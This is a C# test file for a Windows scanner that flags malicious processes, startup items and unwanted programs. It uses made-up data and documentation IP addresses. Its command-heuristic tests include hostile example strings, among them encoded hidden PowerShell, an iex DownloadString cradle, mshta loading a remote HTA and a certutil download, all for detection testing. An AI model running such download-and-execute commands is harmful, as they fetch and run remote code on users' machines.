using System.IO.Compression;
using System.Net;
using System.Text;
using CataCarnica.Core.Scanning;
using CataCarnica.Core.Scanning.Programas;
using CataCarnica.Core.Scanning.Proprio;

namespace CataCarnica.Tests;

/// <summary>Proteção com programas abertos, instalados e inicialização (estados.md §2b). Dados inventados; IPs de documentação (RFC 5737).</summary>
public class ProtecaoProgramasTests
{
    private static readonly AmbientePastas Pastas = new(
        @"C:\Windows", @"C:\Users\Dev", @"C:\Users\Dev\AppData\Local\Temp", @"C:\Users\Dev\AppData\Roaming", @"C:\Users\Dev\AppData\Local",
        @"C:\Users\Dev\Downloads", @"C:\ProgramData", @"C:\Users\Public", @"C:\Program Files", @"C:\Program Files (x86)");

    private static readonly string HashA = new('a', 64);
    private static readonly string HashB = new('b', 64);

    private static AnaliseExe Exe(string caminho, EstadoItem estado = EstadoItem.SemDeteccaoLocal, EstadoAssinatura sig = EstadoAssinatura.SemAssinatura, string? sha = null, params string[] impressoes) =>
        new(caminho, sha ?? HashA, estado, estado == EstadoItem.Suspeito ? "Tenta se injetar em outros programas." : null, estado == EstadoItem.DeteccaoLocal ? "MalwareBazaar" : null, sig,
            sig == EstadoAssinatura.Valida ? "Empresa Exemplo" : null, impressoes);

    private static AnalisadorProgramas Analisador(ListaServidores? s = null, ListaCertificados? c = null, Func<string, bool>? ignorado = null) =>
        new(Pastas, s ?? ListaServidores.Vazia, c ?? ListaCertificados.Vazia, ignorado ?? (_ => false));

    [Fact]
    public void Comando_le_exe_com_e_sem_aspas_e_alvo_do_rundll32()
    {
        Assert.Equal(@"C:\Program Files\App\app.exe", ComandoWin.Ler("\"C:\\Program Files\\App\\app.exe\" --tray").Exe);
        var sem = ComandoWin.Ler(@"C:\Program Files\App\app.exe --tray", existe: c => c == @"C:\Program Files\App\app.exe");
        Assert.Equal(@"C:\Program Files\App\app.exe", sem.Exe);
        Assert.Equal("--tray", sem.Argumentos);
        Assert.Equal(@"C:\Users\Dev\AppData\Roaming\x\y.dll", ComandoWin.Ler(@"rundll32.exe C:\Users\Dev\AppData\Roaming\x\y.dll,Inicio").Alvo);
        Assert.Equal(@"C:\Users\Dev\AppData\Roaming\s.vbs", ComandoWin.Ler(@"wscript.exe //B ""C:\Users\Dev\AppData\Roaming\s.vbs""").Alvo);
        Assert.Null(ComandoWin.Ler("  ").Exe);
    }

    [Theory]
    [InlineData("powershell.exe -w hidden -enc SQBFAFgA", true)]
    [InlineData("powershell -c \"iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')\"", true)]
    [InlineData("mshta.exe https://198.51.100.7/x.hta", true)]
    [InlineData("certutil -urlcache -f http://203.0.113.9/a.exe a.exe", true)]
    [InlineData("\"C:\\Program Files\\Steam\\steam.exe\" -silent", false)]
    [InlineData("powershell.exe -File C:\\Scripts\\backup.ps1", false)]
    public void Heuristica_de_comando(string cmd, bool suspeito) => Assert.Equal(suspeito, HeuristicaComando.Avaliar(cmd) is not null);

    [Fact]
    public void Nome_do_windows_fora_do_lugar_e_imitacao()
    {
        Assert.Null(NomesDoWindows.Disfarce(@"C:\Windows\System32\svchost.exe", @"C:\Windows", true));
        Assert.Null(NomesDoWindows.Disfarce(@"C:\Windows\explorer.exe", @"C:\Windows", true));
        Assert.Contains("fora da pasta do Windows", NomesDoWindows.Disfarce(@"C:\Users\Dev\AppData\Roaming\Microsoft\svchost.exe", @"C:\Windows", false));
        Assert.Contains("imita", NomesDoWindows.Disfarce(@"C:\Users\Dev\AppData\Roaming\svch0st.exe", @"C:\Windows", false));
        Assert.Null(NomesDoWindows.Disfarce(@"C:\Users\Dev\AppData\Roaming\svch0st.exe", @"C:\Windows", true)); // assinado: não acusa imitação
        Assert.Null(NomesDoWindows.Disfarce(@"C:\Games\valorant.exe", @"C:\Windows", false));
    }

    [Fact]
    public void Pastas_arriscadas_e_onde_fica()
    {
        Assert.Equal("pasta de arquivos temporários", Pastas.PastaArriscada(@"C:\Users\Dev\AppData\Local\Temp\x\a.exe"));
        Assert.Equal("Downloads", Pastas.PastaArriscada(@"C:\Users\Dev\Downloads\a.exe"));
        Assert.Null(Pastas.PastaArriscada(@"C:\Users\Dev\AppData\Local\Programs\App\app.exe"));
        Assert.Null(Pastas.PastaArriscada(@"C:\Program Files\App\app.exe"));
        Assert.Equal(@"AppData\Roaming\SysHelper", Pastas.Onde(@"C:\Users\Dev\AppData\Roaming\SysHelper\upd.exe"));
        Assert.Equal(@"C:\Program Files\App", Pastas.Onde(@"C:\Program Files\App\app.exe"));
    }

    [Fact]
    public void Programas_indesejados_pelo_nome_ou_editor()
    {
        Assert.NotNull(ProgramasIndesejados.Procurar("Wave Browser", "Wavesor Software"));
        Assert.NotNull(ProgramasIndesejados.Procurar("Algum app", "OneLaunch Technologies"));
        Assert.Contains("pirata", ProgramasIndesejados.Procurar("KMSpico 10.2"));
        Assert.Null(ProgramasIndesejados.Procurar("Steam", "Valve Corporation"));
    }

    [Fact]
    public void Processo_na_lista_conectado_a_servidor_e_disfarcado_vira_virus()
    {
        var caminho = @"C:\Users\Dev\AppData\Roaming\Microsoft\Windows\svchost.exe";
        var servidores = new ListaServidores([new("203.0.113.10:4782", "XWorm")]);
        var procs = new[]
        {
            new ProcessoAberto(100, "svchost", caminho, false, 2, ["[::ffff:203.0.113.10]:4782"]),
            new ProcessoAberto(101, "svchost", caminho, false, 1, []),
            new ProcessoAberto(200, "Discord", @"C:\Users\Dev\AppData\Local\Discord\app-1\Discord.exe", true, 3, ["198.51.100.1:443"]),
        };
        var r = Analisador(servidores).Processos(procs, c => c.Contains("Discord", StringComparison.Ordinal) ? Exe(c, sig: EstadoAssinatura.Valida) : Exe(c, EstadoItem.DeteccaoLocal));
        var a = Assert.Single(r);
        Assert.Equal(GravidadeAchado.Virus, a.Gravidade);
        Assert.Equal([100, 101], a.Pids);
        Assert.True(a.NomeDoWindows);
        Assert.Contains("lista de vírus do MalwareBazaar", a.Frase);
        Assert.Contains("servidor de vírus conhecido (XWorm)", a.Frase);
        Assert.Equal(@"AppData\Roaming\Microsoft\Windows", a.Onde);
    }

    [Fact]
    public void Sem_assinatura_em_pasta_arriscada_fraco_e_minerador_forte()
    {
        var fraco = new ProcessoAberto(1, "trainer", @"C:\Users\Dev\Downloads\Trainers\trainer.exe", true, 1, []);
        var minerador = new ProcessoAberto(2, "WindowsUpdateHelper", @"C:\Users\Dev\AppData\Local\Temp\wuh\WindowsUpdateHelper.exe", false, 38, []);
        var programa = new ProcessoAberto(3, "app", @"C:\Program Files\App\app.exe", true, 50, []); // sem assinatura, mas lugar normal
        var r = Analisador().Processos([fraco, minerador, programa], c => Exe(c));
        Assert.Equal(2, r.Count);
        Assert.True(r.Single(x => x.Nome == "trainer.exe").Fraco);
        var m = r.Single(x => x.Nome == "WindowsUpdateHelper.exe");
        Assert.False(m.Fraco);
        Assert.Contains("38% do processador", m.Frase);
    }

    [Fact]
    public void Certificado_usado_por_virus_e_ignorados()
    {
        var c = new ListaCertificados(["AB:CD:EF:01:23:45:67:89"]);
        var p = new ProcessoAberto(1, "x", @"C:\Program Files\X\x.exe", true, 0, []);
        var r = Analisador(c: c).Processos([p], cam => Exe(cam, sig: EstadoAssinatura.Valida, impressoes: "abcdef0123456789"));
        Assert.Equal(GravidadeAchado.Virus, Assert.Single(r).Gravidade);

        var chave = AnalisadorProgramas.ChavePrograma(HashA, p.Caminho!);
        Assert.Empty(Analisador(c: c, ignorado: k => k == chave).Processos([p], cam => Exe(cam, sig: EstadoAssinatura.Valida, impressoes: "abcdef0123456789")));
        // Ignorado pelo hash: se o arquivo mudar (outro hash), volta a avisar.
        Assert.Single(Analisador(c: c, ignorado: k => k == chave).Processos([p], cam => Exe(cam, sig: EstadoAssinatura.Valida, sha: HashB, impressoes: "abcdef0123456789")));
    }

    [Fact]
    public void Inicializacao_e_instalados()
    {
        var itens = new[]
        {
            new ItemInicializacao("tarefa|\\SysHelperUpdate", TipoInicializacao.Tarefa, "SysHelperUpdate", @"C:\Users\Dev\AppData\Roaming\SysHelper\upd.exe --silent", @"C:\Users\Dev\AppData\Roaming\SysHelper\upd.exe", "\\SysHelperUpdate"),
            new ItemInicializacao("reg|HKCU|Run|Wave", TipoInicializacao.Registro, "Wavesor SWUpdater", @"C:\Program Files\Wave\up.exe", @"C:\Program Files\Wave\up.exe", @"HKCU\Run", "Wave"),
            new ItemInicializacao("reg|HKCU|Run|Ps", TipoInicializacao.Registro, "Atualizador", "powershell -enc SQBFAFgA", null, @"HKCU\Run", "Ps"),
            new ItemInicializacao("reg|HKCU|Run|Steam", TipoInicializacao.Registro, "Steam", @"""C:\Program Files (x86)\Steam\steam.exe"" -silent", @"C:\Program Files (x86)\Steam\steam.exe", @"HKCU\Run", "Steam"),
        };
        var r = Analisador().Inicializacao(itens, c => c.Contains("Steam", StringComparison.Ordinal) ? Exe(c, sig: EstadoAssinatura.Valida) : Exe(c));
        Assert.Equal(3, r.Count);
        var tarefa = r.Single(a => a.Nome == "Tarefa agendada \"SysHelperUpdate\"");
        Assert.True(tarefa.Fraco);
        Assert.Equal(@"Abre AppData\Roaming\SysHelper\upd.exe", tarefa.Onde);
        Assert.Equal(GravidadeAchado.Indesejado, r.Single(a => a.Nome.StartsWith("Wavesor", StringComparison.Ordinal)).Gravidade);
        Assert.Contains("codificado", r.Single(a => a.Nome == "Atualizador").Frase);

        var inst = Analisador().Instalados([
            new ProgramaInstalado("HKCU|Wave", "Wave Browser", "Wavesor Software", @"C:\Users\Dev\AppData\Local\WaveBrowser", "x", true),
            new ProgramaInstalado("HKLM64|PCAS", "PC App Store - Programas e Jogos Grátis Para Windows (Atualização Automática)", null, null, "y", false),
            new ProgramaInstalado("HKLM64|Steam", "Steam", "Valve Corporation", @"C:\Program Files (x86)\Steam", "z", false),
        ]);
        Assert.Equal(2, inst.Count);
        Assert.Equal("Instalado na sua pasta de usuário · Wavesor Software", inst[0].Onde);
        Assert.Equal("Instalado no PC · Editor desconhecido", inst[1].Onde);
    }

    [Fact]
    public void VirusTotal_limpo_tira_fraco_e_acusacoes_somam()
    {
        var fraco = new AchadoPrograma(TipoAlvo.ProgramaAberto, "k", "t.exe", "Downloads", GravidadeAchado.Suspeito, "Sem assinatura e aberto da Downloads.", "c", HashA, [], Fraco: true);
        Assert.Null(AnalisadorProgramas.ComVirusTotal(fraco, 0, 72));
        var nove = AnalisadorProgramas.ComVirusTotal(fraco, 9, 72)!;
        Assert.Equal(GravidadeAchado.Virus, nove.Gravidade);
        Assert.Contains("9 de 72 antivírus acusam", nove.Frase);
        var forte = fraco with { Fraco = false };
        Assert.Contains("nenhum de 72", AnalisadorProgramas.ComVirusTotal(forte, 0, 72)!.Frase);
        Assert.Equal(GravidadeAchado.Suspeito, AnalisadorProgramas.ComVirusTotal(forte, 2, 72)!.Gravidade);
    }

    private const string CsvThreatFox =
        "################################\n" +
        "# ThreatFox IOCs: recent - CSV format\n" +
        "# \"first_seen_utc\",\"ioc_id\",\"ioc_value\",\"ioc_type\",\"threat_type\",\"fk_malware\",\"malware_alias\",\"malware_printable\",\"last_seen_utc\",\"confidence_level\"\n" +
        "\"2026-12-01 10:00:00\", \"1\", \"203.0.113.10:4782\", \"ip:port\", \"botnet_cc\", \"win.xworm\", \"None\", \"XWorm\", \"\", \"100\"\n" +
        "\"2026-12-01 10:01:00\", \"2\", \"exemplo.invalid\", \"domain\", \"botnet_cc\", \"win.x\", \"None\", \"X\", \"\", \"50\"\n" +
        "\"2026-12-01 10:02:00\", \"3\", \"cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc\", \"sha256_hash\", \"payload\", \"win.y\", \"None\", \"Y\", \"\", \"75\"\n";

    [Fact]
    public void Le_csv_do_ThreatFox_e_de_certificados()
    {
        var tf = LeitoresAbuse.LerThreatFox(new StringReader(CsvThreatFox));
        Assert.Equal("XWorm", tf.Servidores["203.0.113.10:4782"]);
        Assert.Single(tf.Hashes);
        Assert.Equal(3, tf.Linhas);

        var cscb = "# \"first_seen_utc\",\"serial_number\",\"thumbprint\",\"thumbprint_algorithm\",\"subject_cn\"\n" +
                   "\"2026-01-01\",\"0a1b2c3d4e5f\",\"" + new string('d', 64) + "\",\"sha256\",\"Empresa, Ltda\"\n";
        var certs = LeitoresAbuse.LerCertificados(new StringReader(cscb));
        Assert.Contains("0a1b2c3d4e5f", certs);
        Assert.Contains(new string('d', 64), certs);
        Assert.DoesNotContain("sha256", certs);
    }

    [Fact]
    public async Task Ignorados_salvam_e_voltam()
    {
        using var t = new PastaTemporaria();
        var arq = Path.Combine(t.Caminho, "ignorados.json");
        var l = new ListaIgnorados(arq);
        await l.AdicionarAsync(new ItemIgnorado(TipoAlvo.ProgramaAberto, "exe|" + HashA, "trainer.exe", "Downloads", DateTimeOffset.Now));
        var outra = new ListaIgnorados(arq);
        await outra.CarregarAsync();
        Assert.True(outra.Contem("EXE|" + HashA.ToUpperInvariant()));
        await outra.RemoverAsync("exe|" + HashA);
        Assert.Empty(outra.Itens);
    }

    [Fact]
    public async Task Atualiza_as_tres_listas_e_guarda_o_estado()
    {
        using var t = new PastaTemporaria();
        var pasta = Path.Combine(t.Caminho, "bases");
        Directory.CreateDirectory(pasta);
        using var bases = new ColecaoBasesHashes(pasta);
        var srv = new Servidor(new()
        {
            ["/v2/files/exports/CHAVE/full.csv.zip"] = Zip("full.csv", $"\"2026-11-30\",\"{HashA}\"\n\"2026-11-30\",\"{HashB}\"\n"),
            ["/v2/files/exports/CHAVE/cscb.csv"] = Encoding.UTF8.GetBytes("\"serial_number\",\"thumbprint\"\n\"0a1b2c3d4e5f\",\"" + new string('e', 40) + "\"\n"),
        }, threatFox: Zip("full.csv", CsvThreatFox));
        var relogio = new RelogioFixo(new DateTimeOffset(2026, 12, 2, 12, 0, 0, TimeSpan.Zero));
        using (var a = new AtualizadorListas(pasta, bases, srv, relogio))
        {
            await a.CarregarAsync();
            Assert.True(a.Vencida(relogio.Agora));
            var r = await a.AtualizarAsync("CHAVE", forcar: false, null, CancellationToken.None);
            Assert.True(r.Sucesso, r.Mensagem);
            Assert.Equal(1, a.Servidores.Quantidade);
            Assert.Equal(2, a.Certificados.Quantidade);
            Assert.False(a.Vencida(relogio.Agora.AddHours(1)));
        }

        Assert.NotNull(bases.Procurar(Hash256.TentarHex(HashA, out var h) ? h : default));
        using var b = new AtualizadorListas(pasta, bases, srv, relogio);
        await b.CarregarAsync();
        Assert.Equal("XWorm", b.Servidores.Procurar("203.0.113.10:4782"));
        Assert.NotNull(b.Estado.MbCompleta);
        Assert.True(b.Certificados.Contem([new string('e', 40)]));
    }

    [Fact]
    public async Task Chave_recusada_nao_apaga_nada()
    {
        using var t = new PastaTemporaria();
        using var bases = new ColecaoBasesHashes(t.Caminho);
        using var a = new AtualizadorListas(t.Caminho, bases, new Servidor([], codigo: HttpStatusCode.Unauthorized), new RelogioFixo(DateTimeOffset.Now));
        await a.CarregarAsync();
        var r = await a.AtualizarAsync("CHAVE-ERRADA", false, null, CancellationToken.None);
        Assert.False(r.Sucesso);
        Assert.True(r.ChaveRecusada);
        Assert.True(a.Estado.ChaveRecusada);
        Assert.DoesNotContain("CHAVE-ERRADA", r.Mensagem, StringComparison.Ordinal);
    }

    private static byte[] Zip(string nome, string conteudo)
    {
        using var ms = new MemoryStream();
        using (var z = new ZipArchive(ms, ZipArchiveMode.Create, true))
        {
            using var w = new StreamWriter(z.CreateEntry(nome).Open());
            w.Write(conteudo);
        }

        return ms.ToArray();
    }

    private sealed class Servidor(Dictionary<string, byte[]> respostas, byte[]? threatFox = null, HttpStatusCode codigo = HttpStatusCode.OK) : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
        {
            if (codigo != HttpStatusCode.OK)
            {
                return Task.FromResult(new HttpResponseMessage(codigo));
            }

            var u = request.RequestUri!;
            byte[]? b = u.Host.StartsWith("threatfox", StringComparison.Ordinal) ? (u.AbsolutePath.EndsWith("full.csv.zip", StringComparison.Ordinal) ? threatFox : null)
                : respostas.GetValueOrDefault(u.AbsolutePath);
            return Task.FromResult(b is null ? new HttpResponseMessage(HttpStatusCode.NotFound) : new HttpResponseMessage(HttpStatusCode.OK) { Content = new ByteArrayContent(b) });
        }
    }
}
